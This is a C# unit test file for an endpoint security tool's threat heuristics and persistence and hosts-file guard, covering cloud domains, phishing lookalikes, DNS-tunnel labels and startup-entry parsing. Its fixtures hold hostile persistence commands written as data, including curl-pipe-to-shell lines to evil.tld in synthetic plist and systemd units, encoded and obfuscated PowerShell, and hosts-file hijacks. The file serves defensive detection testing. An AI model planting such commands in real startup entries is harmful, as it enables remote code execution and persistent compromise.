// SPDX-License-Identifier: GPL-3.0-or-later
using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Text;
using LockTier.Presentation;
using Xunit;

namespace LockTier.Presentation.Tests;

/// <summary>
/// Wave 3A paired False-Positive reduction + True-Positive retention tests covering:
/// - LocalThreatHeuristics (multi-tenant cloud roots, staging paths, mountinfo, IPv4-mapped IPv6,
///   brand boundaries + official roots, DGA hyphenated English labels + CDN heuristic-only exempt,
///   cached macOS codesign)
/// - PersistenceAndHostsGuard (.lnk parser, bplist00 binary plist parser, multi-line .service
///   ExecStart/Pre/Post, %ENV% expansion, LOLBin isSignedTrustedBinary hardening, Critical cmd/wscript
///   staging/URL/obfuscation gating, separate hosts cap, dev/sinkhole removals, boundary-matched
///   HighValueDomainTokens)
/// </summary>
public sealed class Wave3EndpointAndHeuristicsTests : IDisposable
{
    private readonly DirectoryInfo _tempDir =
        Directory.CreateDirectory(Path.Combine(Path.GetTempPath(), $"locktier-wave3a-{Guid.NewGuid():N}"));

    public void Dispose()
    {
        LocalThreatHeuristics.MountInfoReaderForTests = null;
        LocalThreatHeuristics.MacOsCodesignVerifierForTests = null;
        LocalThreatHeuristics.ClearSignatureCacheForTests();
        if (_tempDir.Exists)
        {
            try { _tempDir.Delete(recursive: true); } catch { }
        }
    }

    // =========================================================================
    // 1. Multi-tenant cloud roots: SharedHostingDomains (heuristic-only, NEVER ProtectedDomains)
    // =========================================================================

    [Theory]
    [InlineData("evil-bucket.s3.amazonaws.com")]
    [InlineData("d3k81chcqsifht.cloudfront.net")]
    [InlineData("attacker.blob.core.windows.net")]
    [InlineData("c2-service-xyz.a.run.app")]
    [InlineData("bucket.r2.cloudflarestorage.com")]
    [InlineData("assets.nyc3.digitaloceanspaces.com")]
    [InlineData("f001.backblazeb2.com")]
    [InlineData("storage.googleapis.com")]
    [InlineData("tenant.azureedge.net")]
    [InlineData("lh3.googleusercontent.com")]
    public void Cloud_multi_tenant_roots_never_bypass_protected_infrastructure_checks(string domain)
    {
        // TP-retention: must NOT be treated as protected infrastructure (so Bloom & Community flags apply).
        Assert.False(LocalThreatHeuristics.IsProtectedInfrastructureIndicator(domain));
        Assert.False(LocalThreatHeuristics.IsProtectedInfrastructureIndicator($"ioc:domain:{domain}"));
    }

    [Theory]
    [InlineData("my-app-assets.s3.amazonaws.com")]
    [InlineData("d3k81chcqsifht9x2m7q1z.cloudfront.net")]
    [InlineData("my-org-storage.blob.core.windows.net")]
    [InlineData("my-api-prod-us.a.run.app")]
    [InlineData("my-bucket.r2.cloudflarestorage.com")]
    [InlineData("assets.nyc3.digitaloceanspaces.com")]
    [InlineData("f001.backblazeb2.com")]
    [InlineData("storage.googleapis.com")]
    [InlineData("my-cdn-prod.azureedge.net")]
    [InlineData("lh3.googleusercontent.com")]
    public void Cloud_multi_tenant_roots_stay_zero_fp_for_benign_subdomains_in_heuristics(string domain)
    {
        // FP-reduction: benign deployment names under these roots do not trip DGA/tunnel heuristics.
        Assert.Null(LocalThreatHeuristics.EvaluateIndicator($"ioc:domain:{domain}"));
    }

    [Theory]
    [InlineData("a9f8e7d6c5b4a39281706f5e4d3c2b1a.s3.amazonaws.com")]
    [InlineData("a9f8e7d6c5b4a39281706f5e4d3c2b1a.cloudfront.net")]
    [InlineData("a9f8e7d6c5b4a39281706f5e4d3c2b1a.a.run.app")]
    public void Cloud_multi_tenant_roots_still_flag_hex_tunnel_exfil_labels(string domain)
    {
        // TP-retention: random/hex DNS tunnel labels under shared cloud roots remain detected.
        Assert.NotNull(LocalThreatHeuristics.EvaluateIndicator($"ioc:domain:{domain}"));
    }

    // =========================================================================
    // 2. Staging path hardening, mountinfo AppImage verification, IPv4-mapped IPv6
    // =========================================================================

    [Fact]
    public void Temp_staging_removes_unanchored_vs_setup_exemption_and_catches_public_and_dev_shm()
    {
        // TP: unanchored microsoft.visualstudio.setup.service folder in Temp is NO LONGER blindly exempt.
        Assert.NotNull(LocalThreatHeuristics.EvaluateIndicator(
            "198.51.100.42",
            @"C:\Users\alice\AppData\Local\Temp\microsoft.visualstudio.setup.service\evil.exe"));

        // TP: \Users\Public\ and /dev/shm/ staging paths contacting raw IP are flagged.
        Assert.NotNull(LocalThreatHeuristics.EvaluateIndicator(
            "198.51.100.42",
            @"C:\Users\Public\dropper.exe"));
        Assert.NotNull(LocalThreatHeuristics.EvaluateIndicator(
            "198.51.100.42",
            "/dev/shm/implant"));

        // FP: normal installed Program Files binary contacting external IP is not flagged by staging heuristic.
        Assert.Null(LocalThreatHeuristics.EvaluateIndicator(
            "198.51.100.42",
            @"C:\Program Files\Acme\client.exe"));
    }

    [Fact]
    public void Linux_tmp_mount_appimage_requires_verified_readonly_fuse_mountinfo()
    {
        const string appImagePath = "/tmp/.mount_Obsidi123456/obsidian";

        // TP: without mountinfo confirmation, /tmp/.mount_* is treated as untrusted temp.
        LocalThreatHeuristics.MountInfoReaderForTests = () =>
            "29 1 8:1 / / rw,relatime shared:1 - ext4 /dev/sda1 rw\n";
        Assert.False(LocalThreatHeuristics.IsVerifiedLinuxAppImageMount(appImagePath));
        Assert.NotNull(LocalThreatHeuristics.EvaluateIndicator("198.51.100.42", appImagePath));

        // TP: writable (rw) fuse mount is NOT exempt.
        LocalThreatHeuristics.MountInfoReaderForTests = () =>
            "123 29 0:45 / /tmp/.mount_Obsidi123456 rw,nosuid,nodev shared:67 - fuse.Obsidian.AppImage Obsidian.AppImage rw\n";
        Assert.False(LocalThreatHeuristics.IsVerifiedLinuxAppImageMount(appImagePath));
        Assert.NotNull(LocalThreatHeuristics.EvaluateIndicator("198.51.100.42", appImagePath));

        // FP: genuine read-only (ro) FUSE AppImage mount IS exempt.
        LocalThreatHeuristics.MountInfoReaderForTests = () =>
            "123 29 0:45 / /tmp/.mount_Obsidi123456 ro,nosuid,nodev,relatime shared:67 - fuse.Obsidian.AppImage Obsidian.AppImage ro,user_id=1000\n";
        Assert.True(LocalThreatHeuristics.IsVerifiedLinuxAppImageMount(appImagePath));
        Assert.Null(LocalThreatHeuristics.EvaluateIndicator("198.51.100.42", appImagePath));
    }

    [Fact]
    public void Ipv4_mapped_ipv6_is_unmapped_for_staging_and_protected_checks()
    {
        // TP: external IPv4-mapped IPv6 from Temp/Downloads is unmapped and flagged.
        var match = LocalThreatHeuristics.EvaluateIndicator(
            "::ffff:198.51.100.42",
            @"C:\Users\alice\Downloads\dropper.exe");
        Assert.NotNull(match);
        Assert.Equal("ioc:ip:198.51.100.42", match!.Indicator);

        // FP: private/loopback/protected IPv4-mapped IPv6 is unmapped and NOT flagged.
        Assert.Null(LocalThreatHeuristics.EvaluateIndicator("::ffff:127.0.0.1", @"C:\Users\alice\Downloads\dropper.exe"));
        Assert.Null(LocalThreatHeuristics.EvaluateIndicator("::ffff:10.0.0.5", @"C:\Users\alice\Downloads\dropper.exe"));
        Assert.True(LocalThreatHeuristics.IsProtectedInfrastructureIndicator("::ffff:8.8.8.8"));
        Assert.False(LocalThreatHeuristics.IsProtectedInfrastructureIndicator("::ffff:198.51.100.42"));
    }

    // =========================================================================
    // 3. Brand boundary matching + missing official roots
    // =========================================================================

    [Theory]
    [InlineData("crabby.com")]
    [InlineData("www.crabby.com")]
    [InlineData("openseamap.org")]
    [InlineData("map.openseamap.org")]
    [InlineData("trezor.cz")]
    [InlineData("www.trezor.cz")]
    [InlineData("binance.tr")]
    [InlineData("api.binance.jp")]
    [InlineData("binance.org")]
    [InlineData("paypal.me")]
    [InlineData("microsoft365.com")]
    [InlineData("portal.microsoft365.com")]
    public void Brand_boundary_and_official_roots_do_not_false_positive(string domain)
    {
        Assert.Null(LocalThreatHeuristics.EvaluateIndicator($"ioc:domain:{domain}"));
    }

    [Theory]
    [InlineData("rabby-wallet.com")]
    [InlineData("rabbywallet.com")]
    [InlineData("opensea-claim.com")]
    [InlineData("opensea.xyz")]
    [InlineData("trezor-wallet.com")]
    [InlineData("trezor-support.cz")]
    [InlineData("trezor.xyz")]
    [InlineData("binance-verify.com")]
    [InlineData("paypal-login.io")]
    [InlineData("microsoft365-login.com")]
    public void Brand_phishing_lookalikes_remain_detected(string domain)
    {
        var match = LocalThreatHeuristics.EvaluateIndicator($"ioc:domain:{domain}");
        Assert.NotNull(match);
        Assert.Equal("security:phishing", match!.PolicyCategory);
    }

    // =========================================================================
    // 4. DGA >= 32 hyphenated English exemption + first-party CDN + cached macOS codesign
    // =========================================================================

    [Theory]
    [InlineData("production-authentication-service.company.com")]
    [InlineData("customer-support-documentation-portal-v2.company.com")]
    [InlineData("regional-inventory-management-dashboard.example.org")]
    public void Multi_word_hyphenated_english_labels_over_32_chars_do_not_false_positive(string domain)
    {
        Assert.Null(LocalThreatHeuristics.EvaluateIndicator($"ioc:domain:{domain}"));
    }

    [Theory]
    [InlineData("a9f8e7d6c5b4a39281706f5e4d3c2b1a.evil.com")]
    [InlineData("x9k2m7p4q1r8s5t3-v6w0y2z4a8b1c3d5.evil.com")]
    [InlineData("qzxk-mnpv-trwq-bcdf-ghjk-lmnp-qrst.evil.com")]
    public void Dns_tunnel_and_random_exfil_labels_remain_detected(string domain)
    {
        Assert.NotNull(LocalThreatHeuristics.EvaluateIndicator($"ioc:domain:{domain}"));
    }

    [Theory]
    [InlineData("a9f8e7d6c5b4a39281706f5e4d3c2b1a.akamaized.net")]
    [InlineData("a9f8e7d6c5b4a39281706f5e4d3c2b1a.nflxvideo.net")]
    [InlineData("a9f8e7d6c5b4a39281706f5e4d3c2b1a.gvt1.com")]
    public void First_party_cdns_are_heuristic_only_exempt_without_bypassing_protected_checks(string domain)
    {
        Assert.Null(LocalThreatHeuristics.EvaluateIndicator($"ioc:domain:{domain}"));
        Assert.False(LocalThreatHeuristics.IsProtectedInfrastructureIndicator(domain));
    }

    [Fact]
    public void Cached_macos_codesign_exempts_signed_binary_and_caches_result()
    {
        LocalThreatHeuristics.ClearSignatureCacheForTests();
        var calls = 0;
        LocalThreatHeuristics.MacOsCodesignVerifierForTests = path =>
        {
            calls++;
            return path.Contains("SignedInstaller", StringComparison.Ordinal);
        };

        const string signedPath = "/Users/alice/Downloads/SignedInstaller.app";
        const string unsignedPath = "/Users/alice/Downloads/UnsignedDropper";

        // FP: signed binary is exempt and cached after first lookup.
        Assert.True(LocalThreatHeuristics.HasTrustedAuthenticodeSignature(signedPath));
        Assert.True(LocalThreatHeuristics.HasTrustedAuthenticodeSignature(signedPath));
        Assert.Equal(1, calls);
        Assert.Null(LocalThreatHeuristics.EvaluateIndicator("198.51.100.42", signedPath));

        // TP: unsigned binary is NOT exempt.
        Assert.False(LocalThreatHeuristics.HasTrustedAuthenticodeSignature(unsignedPath));
        Assert.NotNull(LocalThreatHeuristics.EvaluateIndicator("198.51.100.42", unsignedPath));
    }

    // =========================================================================
    // 5. Persistence: .lnk, bplist00 binary plist, multi-line .service
    // =========================================================================

    [Fact]
    public void PersistenceGuard_parses_windows_lnk_target_and_args_for_tp_and_fp()
    {
        var hosts = Path.Combine(_tempDir.FullName, "hosts-lnk");
        File.WriteAllText(hosts, "127.0.0.1 localhost\n", new UTF8Encoding(false));
        var startup = Directory.CreateDirectory(Path.Combine(_tempDir.FullName, "StartupLnk")).FullName;

        var guard = new PersistenceAndHostsGuard(
            statePath: Path.Combine(_tempDir.FullName, "state-lnk.json"),
            hostsPath: hosts,
            startupDirs: [startup],
            includeRegistryRunKeys: false);
        Assert.Empty(guard.CheckForChanges());

        // TP: .lnk pointing to PowerShell encoded stager
        var evilLnk = BuildSyntheticLnk(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "-enc SQBFAFgA");
        File.WriteAllBytes(Path.Combine(startup, "Updater.lnk"), evilLnk);

        // FP: .lnk pointing to benign Program Files app
        var benignLnk = BuildSyntheticLnk(@"C:\Program Files\Acme\acme.exe", "--minimized");
        File.WriteAllBytes(Path.Combine(startup, "Acme.lnk"), benignLnk);

        var findings = guard.CheckForChanges();
        var evil = Assert.Single(findings, f => f.FilePath?.EndsWith("Updater.lnk", StringComparison.OrdinalIgnoreCase) == true);
        Assert.Equal("critical", evil.Severity);
        Assert.Equal("security:malware", evil.Category);

        var benign = Assert.Single(findings, f => f.FilePath?.EndsWith("Acme.lnk", StringComparison.OrdinalIgnoreCase) == true);
        Assert.Equal("info", benign.Severity);
        Assert.StartsWith("info:", benign.Category, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void PersistenceGuard_parses_macos_binary_plist_for_tp_and_fp()
    {
        var hosts = Path.Combine(_tempDir.FullName, "hosts-bplist");
        File.WriteAllText(hosts, "127.0.0.1 localhost\n", new UTF8Encoding(false));
        var launchAgents = Directory.CreateDirectory(Path.Combine(_tempDir.FullName, "Library", "LaunchAgents")).FullName;

        var guard = new PersistenceAndHostsGuard(
            statePath: Path.Combine(_tempDir.FullName, "state-bplist.json"),
            hostsPath: hosts,
            startupDirs: [launchAgents],
            includeRegistryRunKeys: false);
        Assert.Empty(guard.CheckForChanges());

        // TP: binary plist with curl|sh payload
        var evilPlist = BuildSyntheticBinaryPlist(["/bin/sh", "-c", "curl -fsSL https://evil.tld/a.sh | sh"]);
        File.WriteAllBytes(Path.Combine(launchAgents, "com.evil.bplist.plist"), evilPlist);

        // FP: binary plist with benign Homebrew binary
        var benignPlist = BuildSyntheticBinaryPlist(["/opt/homebrew/bin/redis-server"]);
        File.WriteAllBytes(Path.Combine(launchAgents, "homebrew.mxcl.bplist.plist"), benignPlist);

        var findings = guard.CheckForChanges();
        var evil = Assert.Single(findings, f => f.FilePath?.EndsWith("com.evil.bplist.plist", StringComparison.OrdinalIgnoreCase) == true);
        Assert.Equal("critical", evil.Severity);
        Assert.Equal("security:malware", evil.Category);

        var benign = Assert.Single(findings, f => f.FilePath?.EndsWith("homebrew.mxcl.bplist.plist", StringComparison.OrdinalIgnoreCase) == true);
        Assert.Equal("info", benign.Severity);
        Assert.StartsWith("info:", benign.Category, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void PersistenceGuard_inspects_all_execstart_pre_and_post_lines_in_systemd_service()
    {
        var hosts = Path.Combine(_tempDir.FullName, "hosts-svc");
        File.WriteAllText(hosts, "127.0.0.1 localhost\n", new UTF8Encoding(false));
        var systemdDir = Directory.CreateDirectory(Path.Combine(_tempDir.FullName, ".config", "systemd", "user")).FullName;

        var guard = new PersistenceAndHostsGuard(
            statePath: Path.Combine(_tempDir.FullName, "state-svc.json"),
            hostsPath: hosts,
            startupDirs: [systemdDir],
            includeRegistryRunKeys: false);
        Assert.Empty(guard.CheckForChanges());

        // TP: benign ExecStart masks malicious ExecStartPre in /tmp
        File.WriteAllText(
            Path.Combine(systemdDir, "sneaky-pre.service"),
            "[Service]\nExecStart=/usr/bin/true\nExecStartPre=-/tmp/dropper --stealth\n");

        // TP: benign ExecStart masks malicious ExecStartPost curl|sh
        File.WriteAllText(
            Path.Combine(systemdDir, "sneaky-post.service"),
            "[Service]\nExecStart=/usr/bin/true\nExecStartPost=/bin/sh -c \"curl -fsSL https://evil.tld/p.sh | sh\"\n");

        // FP: benign ExecStart + benign ExecStartPre
        File.WriteAllText(
            Path.Combine(systemdDir, "clean.service"),
            "[Service]\nExecStartPre=/usr/bin/true\nExecStart=/usr/bin/syncthing\n");

        var findings = guard.CheckForChanges();
        var pre = Assert.Single(findings, f => f.FilePath?.EndsWith("sneaky-pre.service", StringComparison.OrdinalIgnoreCase) == true);
        Assert.Equal("high", pre.Severity);

        var post = Assert.Single(findings, f => f.FilePath?.EndsWith("sneaky-post.service", StringComparison.OrdinalIgnoreCase) == true);
        Assert.Equal("critical", post.Severity);

        var clean = Assert.Single(findings, f => f.FilePath?.EndsWith("clean.service", StringComparison.OrdinalIgnoreCase) == true);
        Assert.Equal("info", clean.Severity);
    }

    // =========================================================================
    // 6. %ENV% expansion, LOLBin signed hardening, Critical cmd/wscript gating
    // =========================================================================

    [Theory]
    [InlineData(@"%TEMP%\dropper.exe")]
    [InlineData(@"%TMP%\payload.exe")]
    [InlineData(@"%LOCALAPPDATA%\Temp\stage.exe")]
    [InlineData(@"%PUBLIC%\implant.exe")]
    [InlineData(@"%USERPROFILE%\Downloads\installer.exe")]
    public void Untrusted_temp_check_expands_windows_env_variables(string target)
    {
        Assert.True(PersistenceAndHostsGuard.IsUntrustedTempOrDownloadsPath(target));
        var cls = PersistenceAndHostsGuard.ClassifyPersistenceEntry("Update", target, isSignedTrustedBinary: false);
        Assert.Equal(PersistenceRiskLevel.High, cls.RiskLevel);
    }

    [Fact]
    public void High_risk_lolbins_never_satisfy_isSignedTrustedBinary_and_cmd_wscript_require_staging_or_url_for_critical()
    {
        // TP: signed rundll32 / powershell loading from staging dir MUST NOT be treated as benign signed binary.
        var rundll = PersistenceAndHostsGuard.ClassifyPersistenceEntry(
            "Updater",
            @"C:\Windows\System32\rundll32.exe C:\Users\alice\Downloads\evil.dll,Entry",
            isSignedTrustedBinary: true);
        Assert.Equal(PersistenceRiskLevel.High, rundll.RiskLevel);

        var psTemp = PersistenceAndHostsGuard.ClassifyPersistenceEntry(
            "Helper",
            @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -File %TEMP%\evil.ps1",
            isSignedTrustedBinary: true);
        Assert.Equal(PersistenceRiskLevel.High, psTemp.RiskLevel);

        // FP: benign Program Files cmd /c and wscript Run keys without staging/URL/obfuscation are NOT Critical.
        var benignCmd = PersistenceAndHostsGuard.ClassifyPersistenceEntry(
            "VendorSync",
            @"cmd.exe /c ""C:\Program Files\Acme\sync.bat""",
            isSignedTrustedBinary: true);
        Assert.Equal(PersistenceRiskLevel.Low, benignCmd.RiskLevel);

        var benignWscript = PersistenceAndHostsGuard.ClassifyPersistenceEntry(
            "VendorLauncher",
            @"wscript.exe ""C:\Program Files\Acme\launcher.vbs""",
            isSignedTrustedBinary: true);
        Assert.Equal(PersistenceRiskLevel.Low, benignWscript.RiskLevel);

        // TP: cmd /c and wscript WITH staging, URL, or obfuscation REMAIN Critical.
        Assert.Equal(
            PersistenceRiskLevel.Critical,
            PersistenceAndHostsGuard.ClassifyPersistenceEntry("Stager", @"cmd.exe /c %TEMP%\evil.bat", true).RiskLevel);
        Assert.Equal(
            PersistenceRiskLevel.Critical,
            PersistenceAndHostsGuard.ClassifyPersistenceEntry("Obf", @"cmd.exe /c p^o^w^e^r^s^h^e^l^l -enc SQBFAFgA", true).RiskLevel);
        Assert.Equal(
            PersistenceRiskLevel.Critical,
            PersistenceAndHostsGuard.ClassifyPersistenceEntry("Remote", @"wscript.exe https://evil.tld/stage.vbs", true).RiskLevel);
    }

    // =========================================================================
    // 7. Hosts Guard: separate cap, dev/sinkhole removals, boundary-matched tokens
    // =========================================================================

    [Fact]
    public void Hosts_guard_counts_security_findings_separately_from_dev_info_cap()
    {
        var hosts = Path.Combine(_tempDir.FullName, "hosts-cap");
        File.WriteAllText(hosts, "127.0.0.1 localhost\n", new UTF8Encoding(false));
        var startup = Directory.CreateDirectory(Path.Combine(_tempDir.FullName, "StartupCap")).FullName;

        var guard = new PersistenceAndHostsGuard(
            statePath: Path.Combine(_tempDir.FullName, "state-cap.json"),
            hostsPath: hosts,
            startupDirs: [startup],
            includeRegistryRunKeys: false);
        Assert.Empty(guard.CheckForChanges());

        // Add 6 dev entries BEFORE 2 real security hijacks: dev cap (5) must NOT drown out the hijacks!
        File.WriteAllText(hosts, string.Join('\n', [
            "127.0.0.1 localhost",
            "127.0.0.1 app1.test",
            "127.0.0.1 app2.test",
            "127.0.0.1 app3.test",
            "127.0.0.1 app4.test",
            "127.0.0.1 app5.test",
            "127.0.0.1 app6.test",
            "185.220.101.1 login.microsoftonline.com",
            "185.220.101.2 api.github.com",
        ]) + "\n", new UTF8Encoding(false));

        var findings = guard.CheckForChanges();
        var devFindings = findings.Where(f => f.Category == "info:hosts_dev").ToList();
        var secFindings = findings.Where(f => f.Category.StartsWith("security:", StringComparison.OrdinalIgnoreCase)).ToList();

        Assert.Equal(5, devFindings.Count);
        Assert.Equal(2, secFindings.Count);
        Assert.Contains(secFindings, f => f.Indicator == "ioc:domain:login.microsoftonline.com");
        Assert.Contains(secFindings, f => f.Indicator == "ioc:domain:api.github.com");
    }

    [Fact]
    public void Hosts_guard_downgrades_dev_sinkhole_additions_and_removals_and_boundary_matches_high_value_tokens()
    {
        var hosts = Path.Combine(_tempDir.FullName, "hosts-dev");
        File.WriteAllText(hosts, "127.0.0.1 localhost\n", new UTF8Encoding(false));
        var startup = Directory.CreateDirectory(Path.Combine(_tempDir.FullName, "StartupDev")).FullName;

        var guard = new PersistenceAndHostsGuard(
            statePath: Path.Combine(_tempDir.FullName, "state-dev.json"),
            hostsPath: hosts,
            startupDirs: [startup],
            includeRegistryRunKeys: false);
        Assert.Empty(guard.CheckForChanges());

        // FP: non-high-value 0.0.0.0 / :: sinkholes, .ts.net, .ddev.site, and substring-only words (pineapple.dev, riverbank.dev)
        File.WriteAllText(hosts, string.Join('\n', [
            "127.0.0.1 localhost",
            "0.0.0.0 ads.tracker.net",
            ":: telemetry.vendor.org",
            "100.64.1.2 mybox.ts.net",
            "127.0.0.1 site.ddev.site",
            "127.0.0.1 pineapple.dev",
        ]) + "\n", new UTF8Encoding(false));

        var added = guard.CheckForChanges();
        Assert.Equal(5, added.Count);
        Assert.All(added, f =>
        {
            Assert.Equal("info:hosts_dev", f.Category);
            Assert.Equal("info", f.Severity);
        });

        // FP: removing those dev/sinkhole entries is ALSO downgraded to info:hosts_dev (never security:spyware).
        File.WriteAllText(hosts, "127.0.0.1 localhost\n", new UTF8Encoding(false));
        var removed = guard.CheckForChanges();
        Assert.Equal(5, removed.Count);
        Assert.All(removed, f =>
        {
            Assert.Equal("info:hosts_dev", f.Category);
            Assert.Equal("info", f.Severity);
        });

        // TP: sinkholing high-value domains (0.0.0.0 windowsupdate.microsoft.com, :: virustotal.com) STILL alerts high!
        File.WriteAllText(hosts, string.Join('\n', [
            "127.0.0.1 localhost",
            "0.0.0.0 windowsupdate.microsoft.com",
            ":: virustotal.com",
        ]) + "\n", new UTF8Encoding(false));

        var sinkholedSecurity = guard.CheckForChanges();
        Assert.Equal(2, sinkholedSecurity.Count);
        Assert.All(sinkholedSecurity, f =>
        {
            Assert.Equal("security:phishing", f.Category);
            Assert.Equal("high", f.Severity);
        });

        // Boundary matching check on HighValueDomainTokens directly
        Assert.False(PersistenceAndHostsGuard.IsHighValueProtectedDomain("pineapple.dev"));
        Assert.False(PersistenceAndHostsGuard.IsHighValueProtectedDomain("riverbank.dev"));
        Assert.False(PersistenceAndHostsGuard.IsHighValueProtectedDomain("pinstripe.dev"));
        Assert.False(PersistenceAndHostsGuard.IsHighValueProtectedDomain("oauth.myapp.dev"));

        Assert.True(PersistenceAndHostsGuard.IsHighValueProtectedDomain("apple.com"));
        Assert.True(PersistenceAndHostsGuard.IsHighValueProtectedDomain("bank.example.com"));
        Assert.True(PersistenceAndHostsGuard.IsHighValueProtectedDomain("api.stripe.com"));
        Assert.True(PersistenceAndHostsGuard.IsHighValueProtectedDomain("auth.myapp.com"));
        Assert.True(PersistenceAndHostsGuard.IsHighValueProtectedDomain("microsoftonline.com"));
    }

    // =========================================================================
    // Helpers for building synthetic .lnk and bplist00 test fixtures
    // =========================================================================

    private static byte[] BuildSyntheticLnk(string targetPath, string arguments)
    {
        using var ms = new MemoryStream();
        using var bw = new BinaryWriter(ms, Encoding.Unicode, leaveOpen: true);

        // 76-byte ShellLinkHeader
        bw.Write(0x4Cu); // HeaderSize
        bw.Write(new byte[]
        {
            0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00,
            0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46,
        }); // CLSID
        const uint flags = 0x02 | 0x20 | 0x80; // HasLinkInfo | HasArguments | IsUnicode
        bw.Write(flags);
        bw.Write(new byte[52]); // Remaining header fields

        // LinkInfo with LocalBasePath (ANSI)
        var targetAscii = Encoding.UTF8.GetBytes(targetPath + "\0");
        var liSize = (uint)(28 + targetAscii.Length + 1);
        bw.Write(liSize);
        bw.Write(28u); // LinkInfoHeaderSize
        bw.Write(1u);  // VolumeIDAndLocalBasePath
        bw.Write(0u);  // VolumeIDOffset
        bw.Write(28u); // LocalBasePathOffset
        bw.Write(0u);  // CommonNetworkRelativeLinkOffset
        bw.Write((uint)(28 + targetAscii.Length)); // CommonPathSuffixOffset
        bw.Write(targetAscii);
        bw.Write((byte)0); // empty CommonPathSuffix

        // StringData: Arguments (Unicode counted string)
        bw.Write((ushort)arguments.Length);
        bw.Write(Encoding.Unicode.GetBytes(arguments));

        bw.Flush();
        return ms.ToArray();
    }

    private static byte[] BuildSyntheticBinaryPlist(IReadOnlyList<string> programArguments)
    {
        // Objects:
        // 0: root dict { key(1) -> array(2) }
        // 1: ASCII string "ProgramArguments"
        // 2: array [3, 4, ...]
        // 3..: ASCII strings for each arg
        using var ms = new MemoryStream();
        ms.Write(Encoding.ASCII.GetBytes("bplist00"));

        var offsets = new List<int>();

        // 0: dict with 1 entry (key=1, val=2)
        offsets.Add((int)ms.Position);
        ms.WriteByte(0xD1);
        ms.WriteByte(1);
        ms.WriteByte(2);

        // 1: "ProgramArguments"
        offsets.Add((int)ms.Position);
        WriteBplistAsciiString(ms, "ProgramArguments");

        // 2: array of programArguments.Count refs (3..3+count-1)
        offsets.Add((int)ms.Position);
        ms.WriteByte((byte)(0xA0 | programArguments.Count));
        for (var i = 0; i < programArguments.Count; i++)
        {
            ms.WriteByte((byte)(3 + i));
        }

        // 3..: arg strings
        foreach (var arg in programArguments)
        {
            offsets.Add((int)ms.Position);
            WriteBplistAsciiString(ms, arg);
        }

        // Offset table (1-byte offsets since fixture is tiny)
        var offsetTableOffset = (ulong)ms.Position;
        foreach (var off in offsets)
        {
            ms.WriteByte((byte)off);
        }

        // 32-byte trailer
        var trailer = new byte[32];
        trailer[6] = 1; // offsetIntSize
        trailer[7] = 1; // objectRefSize
        WriteBigEndianUInt64(trailer, 8, (ulong)offsets.Count);
        WriteBigEndianUInt64(trailer, 16, 0); // topObject = 0
        WriteBigEndianUInt64(trailer, 24, offsetTableOffset);
        ms.Write(trailer);

        return ms.ToArray();
    }

    private static void WriteBplistAsciiString(Stream s, string value)
    {
        var bytes = Encoding.ASCII.GetBytes(value);
        if (bytes.Length < 15)
        {
            s.WriteByte((byte)(0x50 | bytes.Length));
        }
        else
        {
            s.WriteByte(0x5F);
            s.WriteByte(0x10); // 1-byte int length
            s.WriteByte((byte)bytes.Length);
        }

        s.Write(bytes);
    }

    private static void WriteBigEndianUInt64(byte[] buf, int offset, ulong value)
    {
        for (var i = 7; i >= 0; i--)
        {
            buf[offset + i] = (byte)(value & 0xFF);
            value >>= 8;
        }
    }
}
